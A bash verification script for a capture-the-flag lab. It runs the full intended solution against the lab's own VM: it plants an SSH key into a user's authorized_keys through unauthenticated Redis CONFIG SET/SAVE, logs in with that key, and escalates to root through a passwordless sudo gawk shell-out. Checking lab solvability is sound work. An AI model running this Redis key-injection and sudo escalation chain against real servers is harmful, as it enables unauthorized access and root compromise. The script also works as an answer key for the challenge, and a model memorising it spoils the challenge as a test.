#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH as ctfbuilder, standing
# in for "the player's own attacking machine") for the recon and
# Redis-protocol steps, and a direct SSH connection to the guest's
# forwarded port 22 (as tcache, using a key this script injects for
# real) for the foothold + privilege-escalation steps.
#
# Flags 4-6 exercise the REAL unauthenticated-Redis RCE technique: no
# requirepass, protected-mode disabled, and enable-protected-configs
# explicitly re-enabled (the genuine, documented prerequisite on a
# modern Redis build -- see README.md) let an unauthenticated client
# SET a key containing a valid SSH public key, CONFIG SET dir to
# tcache's own .ssh directory, CONFIG SET dbfilename to
# authorized_keys, and SAVE -- writing a real, parseable
# authorized_keys file onto disk as a side effect of an ordinary RDB
# snapshot. This script performs that exact technique for real against
# the box's real redis-server, not a simulation, and then logs in over
# real SSH using the key it just planted.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2220
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
SCP() { scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'fathomline-expert-telemetrycache:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Attacker-side prerequisites (ctfbuilder standing in for the player's own box) =="
SSH "command -v redis-cli >/dev/null 2>&1" || { echo "redis-cli missing on guest -- provisioning didn't install redis-server?" >&2; exit 1; }

echo "== Flags 1-3: cached telemetry/ops data in the exposed, unauthenticated cache =="
F1=$(SSH "redis-cli -h 127.0.0.1 -p 6379 GET cache:banner" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"
F2=$(SSH "redis-cli -h 127.0.0.1 -p 6379 GET ops:writepaths" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"
F3=$(SSH "redis-cli -h 127.0.0.1 -p 6379 GET ops:debug" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 3 "$F3"

echo "== Flags 4-6: the real unauthenticated-Redis RCE (SSH key injection via RDB SAVE) =="
rm -f /tmp/ttc-verify-id /tmp/ttc-verify-id.pub /tmp/ttc-verify-payload.txt
ssh-keygen -t ed25519 -N "" -C "ttc-verify" -f /tmp/ttc-verify-id >/dev/null
{
  echo
  echo
  cat /tmp/ttc-verify-id.pub
  echo
  echo
} > /tmp/ttc-verify-payload.txt
SCP /tmp/ttc-verify-payload.txt "$HOST:/tmp/ttc-verify-payload.txt"

SSH "cat /tmp/ttc-verify-payload.txt | redis-cli -h 127.0.0.1 -p 6379 -x set sshkey"
SSH "redis-cli -h 127.0.0.1 -p 6379 config set dir /home/tcache/.ssh"
SSH "redis-cli -h 127.0.0.1 -p 6379 config set dbfilename authorized_keys"
SSH "redis-cli -h 127.0.0.1 -p 6379 save"

F4=0
for i in $(seq 1 15); do
    OUT=$(SSH "redis-cli -h 127.0.0.1 -p 6379 GET telemetry:alerts:hijack" 2>/dev/null | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" || true)
    if [ -n "$OUT" ]; then F4="$OUT"; break; fi
    sleep 2
done
check 4 "$F4"

F5=0
for i in $(seq 1 15); do
    OUT=$(SSH "redis-cli -h 127.0.0.1 -p 6379 GET telemetry:alerts:keywrite" 2>/dev/null | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" || true)
    if [ -n "$OUT" ]; then F5="$OUT"; break; fi
    sleep 2
done
check 5 "$F5"

echo "Authorized_keys planted via a real RDB SAVE. Logging in as tcache for real..."
rm -f /tmp/ttc-verify-session.out
( timeout 25 ssh -i /tmp/ttc-verify-id -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
    tcache@127.0.0.1 "sleep 6; echo FLAG7START; cat user.txt; echo FLAG8START; cat notes.txt" \
    > /tmp/ttc-verify-session.out 2>/tmp/ttc-verify-session.err ) &
SSH_PID=$!

F6=0
for i in $(seq 1 10); do
    OUT=$(SSH "redis-cli -h 127.0.0.1 -p 6379 GET telemetry:alerts:firstlogin" 2>/dev/null | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" || true)
    if [ -n "$OUT" ]; then F6="$OUT"; break; fi
    sleep 1
done
wait "$SSH_PID" || true
check 6 "$F6"

echo "== Flags 7-8: real SSH foothold as tcache, using the key just planted =="
SESSION_OUT=$(cat /tmp/ttc-verify-session.out)
if [ -z "$SESSION_OUT" ]; then
    echo "tcache SSH session produced no output:" >&2
    cat /tmp/ttc-verify-session.err >&2 || true
    exit 1
fi
F7=$(echo "$SESSION_OUT" | sed -n '/FLAG7START/,/FLAG8START/p' | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 7 "$F7"
F8=$(echo "$SESSION_OUT" | sed -n '/FLAG8START/,$p' | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flags 9-10: real 'gawk' GTFOBins privesc (passwordless sudo) =="
ROOT_OUT=$(timeout 20 ssh -i /tmp/ttc-verify-id -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
    tcache@127.0.0.1 "sudo gawk 'BEGIN {system(\"cat /var/log/telemetrycache_ops.log; cat /root/root.txt\")}'")
F9=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n '1p')
check 9 "$F9"
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n '2p')
check 10 "$F10"

echo "== Confirming tcache genuinely has no broader sudo rights =="
timeout 15 ssh -i /tmp/ttc-verify-id -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
    tcache@127.0.0.1 "sudo -l" 2>/dev/null || true

echo "== Cleanup =="
SSH "redis-cli -h 127.0.0.1 -p 6379 config set dir /var/lib/redis-telemetry" 2>/dev/null || true
SSH "redis-cli -h 127.0.0.1 -p 6379 config set dbfilename dump.rdb" 2>/dev/null || true
SSH "redis-cli -h 127.0.0.1 -p 6379 del sshkey" 2>/dev/null || true
SSH "rm -f /tmp/ttc-verify-payload.txt" 2>/dev/null || true
rm -f /tmp/ttc-verify-id /tmp/ttc-verify-id.pub /tmp/ttc-verify-payload.txt /tmp/ttc-verify-session.out /tmp/ttc-verify-session.err

echo
echo "All 10 flags verified end-to-end, including a real live unauthenticated-Redis RCE (RDB-write SSH key injection) and a real SSH foothold + sudo GTFOBins root escalation."
